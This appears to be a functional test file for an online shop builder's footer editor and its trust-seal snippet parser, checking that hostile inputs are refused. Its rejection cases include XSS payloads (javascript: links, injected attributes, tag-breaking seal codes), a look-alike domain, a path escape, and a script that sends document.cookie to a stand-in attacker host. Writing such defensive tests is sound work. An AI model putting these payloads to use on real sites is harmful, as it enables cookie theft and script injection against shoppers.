import testUtils from "@adonisjs/core/services/test_utils";
import db from "@adonisjs/lucid/services/db";
import type { DesignDocument, SectionInstance } from "@calibra/composer";
import { test } from "@japa/runner";
import { DateTime } from "luxon";

import { createCategory } from "#tests/functional/catalog/helpers";
import {
    auditCount,
    bazaarDefault,
    createOwner,
    dropOtherTenant,
    ensureOtherTenant,
    OTHER_TENANT_ID,
    readyToWrite,
    startSession,
    tab,
    useTemplate,
} from "#tests/helpers/composer";

/**
 * The site-wide footer through the API: the draft carries it in `document.site`, a save validates
 * every footer block (structured links of THIS shop, phones, email, social handles, seal
 * identifiers), publish serves it to shoppers with its links resolved, and the seal parser reads
 * only the identifiers out of an official snippet (hostile text refused).
 */

const footer = (doc: DesignDocument) => doc.site.zones.footer!;
const block = (doc: DesignDocument, type: string) => footer(doc).find((section) => section.type === `bazaar.${type}`)!;

function issueCodes(body: unknown): string[] {
    const errors = (body as { errors?: Array<{ issues?: Array<{ code: string }> }> }).errors ?? [];
    return errors.flatMap((error) => (error.issues ?? []).map((issue) => issue.code));
}

async function editor(client: Parameters<typeof startSession>[0]) {
    const owner = await createOwner({ name: "Mina" });
    return tab(client, await startSession(client, owner));
}

async function foreignCategory(): Promise<number> {
    const now = DateTime.utc().toSQL()!;
    const [row] = (await db
        .connection("postgres_admin")
        .table("product_categories")
        .insert({
            tenant_id: OTHER_TENANT_ID,
            display: "default",
            menu_order: 0,
            attributes: JSON.stringify({}),
            created_at: now,
            updated_at: now,
        })
        .returning("id")) as Array<{ id: number }>;
    return Number(row!.id);
}

const ENAMAD_SNIPPET = `<a referrerpolicy='origin' target='_blank' href='https://trustseal.enamad.ir/?id=382892&Code=eCXutN3fhP65ENbdy0gZFNzsFVimIVml'><img referrerpolicy='origin' src='https://trustseal.enamad.ir/logo.aspx?id=382892&Code=eCXutN3fhP65ENbdy0gZFNzsFVimIVml' alt='' style='cursor:pointer' code='eCXutN3fhP65ENbdy0gZFNzsFVimIVml'></a>`;
const SAMANDEHI_SNIPPET = `<img referrerpolicy='origin' id='rgvjfukzapfufukzesgtsizp' style='cursor:pointer' onclick='window.open("https://logo.samandehi.ir/Verify.aspx?id=365609&p=xlaogvkadshwgvkaobpdpfvl", "Popup","toolbar=no, scrollbars=no, location=no, statusbar=no, menubar=no, resizable=0, width=450, height=630, top=30")' alt='logo-samandehi' src='https://logo.samandehi.ir/logo.aspx?id=365609&p=qftiwlbqujynwlbqlymabsiy'/>`;
const ECUNION_SNIPPET = `<img src="/x.png" onclick="window.open('https://ecunion.ir/verify/divar.ir?token=44770755b49ddd059bcd','Popup','width=580')">`;

test.group("Composer footer: the site-wide region", (group) => {
    group.each.setup(async () => {
        await ensureOtherTenant();
        const truncate = await testUtils.db().truncate();
        await truncate();
        await ensureOtherTenant();
        await useTemplate("bazaar");
    });
    group.teardown(async () => {
        await useTemplate("default");
        await db.connection("postgres_admin").from("product_categories").where("tenant_id", OTHER_TENANT_ID).delete();
        await dropOtherTenant();
    });

    test("the draft carries the default footer (today's three link columns)", async ({ client, assert }) => {
        const tabA = await editor(client);
        const res = await tabA.get("/api/v1/composer/design");
        res.assertStatus(200);
        res.assertAgainstApiSpec();
        const { document } = (res.body() as { data: { document: DesignDocument } }).data;
        assert.equal(document.schema, 2);
        assert.deepEqual(footer(document), footer(bazaarDefault()));
        const columns = block(document, "footer_links").settings.columns as Array<{ id: string; source: string }>;
        assert.deepEqual(
            columns.map((column) => [column.id, column.source]),
            [
                ["fc_categories", "top_categories"],
                ["fc_account", "links"],
                ["fc_shopping", "links"],
            ],
        );
    });

    test("saves a fully customized footer, audits it as a site change, publishes it resolved", async ({ client, assert }) => {
        const tabA = await editor(client);
        const category = await createCategory({ fa: { name: "گوشی" }, en: { name: "Phones" } });
        const { document } = await readyToWrite(tabA);
        block(document, "footer_contact").settings = {
            phones: ["۰۲۱-۶۱۹۳۰۰۰۰", "+98 912 123 4567"],
            email: "Support@Volta.IR",
            hours: { fa: "هر روز ۹ تا ۲۱", en: "Daily 9–21" },
            address: { fa: "تهران، خیابان ولیعصر" },
        };
        block(document, "footer_social").settings = {
            title: null,
            links: [
                { network: "instagram", handle: "https://www.instagram.com/volta.shop/" },
                { network: "telegram", handle: "@volta_shop" },
                { network: "whatsapp", handle: "09121234567" },
            ],
        };
        block(document, "footer_seals").settings = {
            seals: [
                { provider: "enamad", id: "382892", code: "eCXutN3fhP65ENbdy0gZFNzsFVimIVml" },
                { provider: "ecunion", id: "www.Volta.ir", code: "44770755b49ddd059bcd" },
            ],
        };
        block(document, "footer_about").settings = { title: { fa: "درباره ولتا" }, body: { fa: "ولتا از ۱۴۰۰…\nارسال سریع." } };
        block(document, "footer_links").settings = {
            columns: [
                {
                    id: "fc_help01",
                    title: { fa: "راهنما", en: "Help" },
                    source: "links",
                    links: [
                        { id: "fl_cat001", link: { v: 1, kind: "category", id: Number(category.id) } },
                        { id: "fl_ext001", link: { v: 1, kind: "url", href: "https://blog.volta.ir/", label: { fa: "وبلاگ" } } },
                    ],
                },
            ],
        };
        const seals = footer(document).find((s) => s.type === "bazaar.footer_seals")!;
        footer(document).splice(footer(document).indexOf(seals), 1);
        footer(document).unshift(seals);

        const before = await auditCount("composer.draft.save");
        const saved = await tabA.put("/api/v1/composer/design", { base_revision: 0, document });
        saved.assertStatus(200);
        saved.assertAgainstApiSpec();
        const stored = (saved.body() as { data: { document: DesignDocument } }).data.document;
        assert.equal(footer(stored)[0]!.type, "bazaar.footer_seals");
        assert.deepEqual(block(stored, "footer_contact").settings.phones, ["02161930000", "09121234567"]);
        assert.equal(block(stored, "footer_contact").settings.email, "Support@volta.ir");
        assert.deepEqual(block(stored, "footer_social").settings.links, [
            { network: "instagram", handle: "volta.shop" },
            { network: "telegram", handle: "volta_shop" },
            { network: "whatsapp", handle: "989121234567" },
        ]);
        assert.deepEqual((block(stored, "footer_seals").settings.seals as Array<{ id: string }>)[1]!.id, "volta.ir");
        assert.equal(await auditCount("composer.draft.save"), before + 1);
        const audit = await db.from("admin_audit_log").where("action", "composer.draft.save").orderBy("id", "desc").first();
        const payload = typeof audit.payload === "string" ? JSON.parse(audit.payload) : audit.payload;
        assert.include(JSON.stringify(payload), '"site":true');

        (await tabA.post("/api/v1/composer/publish", { base_revision: 1 })).assertStatus(201);
        const res = await client.get("/api/v1/storefront/design").header("Accept-Language", "en");
        res.assertStatus(200);
        res.assertAgainstApiSpec();
        const body = res.body() as { data: { document: DesignDocument; refs: { links: Record<string, { label: string }> } } };
        assert.equal(footer(body.data.document)[0]!.type, "bazaar.footer_seals");
        assert.equal(body.data.refs.links[`category:${category.id}`]!.label, "Phones");
    });

    const refused: Array<[string, (doc: DesignDocument, ids: { foreign: number }) => void, string]> = [
        [
            "another shop's category in a column",
            (doc, ids) => {
                block(doc, "footer_links").settings.columns = [
                    {
                        id: "fc_x00001",
                        title: { fa: "x" },
                        source: "links",
                        links: [{ id: "fl_x00001", link: { v: 1, kind: "category", id: ids.foreign } }],
                    },
                ];
            },
            "link_not_found",
        ],
        [
            "a script link in a column",
            (doc) => {
                block(doc, "footer_links").settings.columns = [
                    {
                        id: "fc_x00001",
                        title: { fa: "x" },
                        source: "links",
                        links: [{ id: "fl_x00001", link: "javascript:alert(1)" }],
                    },
                ];
            },
            "link_invalid",
        ],
        [
            "markup in a column title",
            (doc) => {
                block(doc, "footer_links").settings.columns = [
                    { id: "fc_x00001", title: { fa: "<img src=x>" }, source: "links", links: [] },
                ];
            },
            "text_html",
        ],
        [
            "a phone that is not a number",
            (doc) => void (block(doc, "footer_contact").settings.phones = ["call us"]),
            "phone_invalid",
        ],
        ["a malformed email", (doc) => void (block(doc, "footer_contact").settings.email = "support@volta"), "email_invalid"],
        [
            "a profile URL of another site",
            (doc) =>
                void (block(doc, "footer_social").settings.links = [
                    { network: "instagram", handle: "https://evil.example/volta" },
                ]),
            "social_invalid",
        ],
        [
            "a seal with a forged code",
            (doc) =>
                void (block(doc, "footer_seals").settings.seals = [{ provider: "enamad", id: "19077", code: "x'><script>" }]),
            "seal_invalid",
        ],
        [
            "a raw snippet instead of identifiers",
            (doc) => void (block(doc, "footer_seals").settings.seals = [{ provider: "enamad", snippet: ENAMAD_SNIPPET }]),
            "setting_invalid",
        ],
        [
            "a footer block on a page",
            (doc) => doc.pages.home!.zones.main!.push(structuredClone(block(doc, "footer_about")) as SectionInstance),
            "duplicate_id",
        ],
    ];
    for (const [name, mutate, expected] of refused) {
        test(`refuses ${name} (422 ${expected})`, async ({ client, assert }) => {
            const tabA = await editor(client);
            const ids = { foreign: await foreignCategory() };
            const { document } = await readyToWrite(tabA);
            mutate(document, ids);
            const res = await tabA.put("/api/v1/composer/design", { base_revision: 0, document });
            res.assertStatus(422);
            assert.include(issueCodes(res.body()), expected);
        });
    }

    test("accepts a schema-1 document from an older tab and stores it as schema 2", async ({ client, assert }) => {
        const tabA = await editor(client);
        const { document } = await readyToWrite(tabA);
        const { site: _site, ...rest } = document;
        const saved = await tabA.put("/api/v1/composer/design", { base_revision: 0, document: { ...rest, schema: 1 } });
        saved.assertStatus(200);
        const stored = (saved.body() as { data: { document: DesignDocument; revision: number } }).data;
        assert.equal(stored.document.schema, 2);
        assert.deepEqual(footer(stored.document), footer(bazaarDefault()));
        assert.equal(stored.revision, 0);
    });
});

test.group("Composer footer: trust seal snippets", (group) => {
    group.each.setup(async () => {
        const truncate = await testUtils.db().truncate();
        await truncate();
        await useTemplate("bazaar");
    });
    group.teardown(async () => {
        await useTemplate("default");
    });

    test("needs an editor session", async ({ client }) => {
        const res = await client.post("/api/v1/composer/seals/parse").json({ provider: "enamad", input: ENAMAD_SNIPPET });
        res.assertStatus(401);
    });

    for (const [provider, snippet, expected] of [
        ["enamad", ENAMAD_SNIPPET, { id: "382892", code: "eCXutN3fhP65ENbdy0gZFNzsFVimIVml" }],
        ["samandehi", SAMANDEHI_SNIPPET, { id: "365609", code: "xlaogvkadshwgvkaobpdpfvl" }],
        ["ecunion", ECUNION_SNIPPET, { id: "divar.ir", code: "44770755b49ddd059bcd" }],
    ] as const) {
        test(`reads only the identifiers out of an official ${provider} snippet`, async ({ client, assert }) => {
            const tabA = await editor(client);
            const res = await tabA.post("/api/v1/composer/seals/parse", { provider, input: snippet });
            res.assertStatus(200);
            res.assertAgainstApiSpec();
            const data = (res.body() as { data: Record<string, string> }).data;
            assert.deepEqual({ id: data.id, code: data.code }, expected);
            assert.equal(data.provider, provider);
            assert.isTrue(data.verify_url!.startsWith("https://"));
            assert.notInclude(JSON.stringify(res.body()), "<");
        });
    }

    for (const [name, provider, input] of [
        ["a look-alike host", "enamad", `<a href="https://trustseal.enamad.ir.evil.com/?id=19077&Code=sScdOJOzhFxtcEqkjP7P">`],
        ["another provider's snippet", "enamad", SAMANDEHI_SNIPPET],
        ["only the image URL", "enamad", `<img src="https://trustseal.enamad.ir/logo.aspx?id=19077&Code=sScdOJOzhFxtcEqkjP7P">`],
        ["a script with no seal", "samandehi", `<script>fetch("https://evil.example/?c="+document.cookie)</script>`],
        ["an injected attribute", "enamad", `https://trustseal.enamad.ir/?id=19077"onmouseover="x&Code=sScdOJOzhFxtcEqkjP7P`],
        ["a path escape in the domain", "ecunion", "https://ecunion.ir/verify/a.ir%2F..%2F..?token=44770755b49ddd059bcd"],
    ] as const) {
        test(`refuses ${name} (422 E_SEAL_UNRECOGNIZED)`, async ({ client, assert }) => {
            const tabA = await editor(client);
            const res = await tabA.post("/api/v1/composer/seals/parse", { provider, input });
            res.assertStatus(422);
            const errors = (res.body() as { errors: Array<{ code: string }> }).errors;
            assert.equal(errors[0]!.code, "E_SEAL_UNRECOGNIZED");
            assert.notInclude(JSON.stringify(res.body()), "evil");
        });
    }

    test("refuses an unknown provider and oversized input (422)", async ({ client }) => {
        const tabA = await editor(client);
        (await tabA.post("/api/v1/composer/seals/parse", { provider: "fake", input: ENAMAD_SNIPPET })).assertStatus(422);
        (await tabA.post("/api/v1/composer/seals/parse", { provider: "enamad", input: "a".repeat(4001) })).assertStatus(422);
    });
});
